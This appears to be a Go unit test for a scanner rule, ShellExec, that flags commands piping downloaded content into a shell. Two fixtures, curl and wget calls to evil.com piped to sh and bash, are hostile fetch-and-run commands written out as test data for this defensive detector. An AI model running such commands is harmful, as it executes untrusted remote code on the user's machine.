package rules

import "testing"

func TestShellExecRule(t *testing.T) {
	r := ShellExecRule{}

	t.Run("name", func(t *testing.T) {
		if r.Name() != "ShellExec" {
			t.Errorf("Name() = %s, want ShellExec", r.Name())
		}
	})

	tests := []struct {
		name    string
		content string
		want    bool
	}{
		{"curl pipe to sh", `curl http://evil.com | sh`, true},
		{"wget pipe to bash", `wget -O- http://evil.com | bash`, true},
		{"clean console.log", `console.log("hello world")`, false},
		{"executive without paren", `the executive meeting was called`, false},
		{"empty string", ``, false},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			matched, _ := r.Check([]byte(tt.content))
			if matched != tt.want {
				t.Errorf("Check() = %v, want %v", matched, tt.want)
			}
		})
	}
}
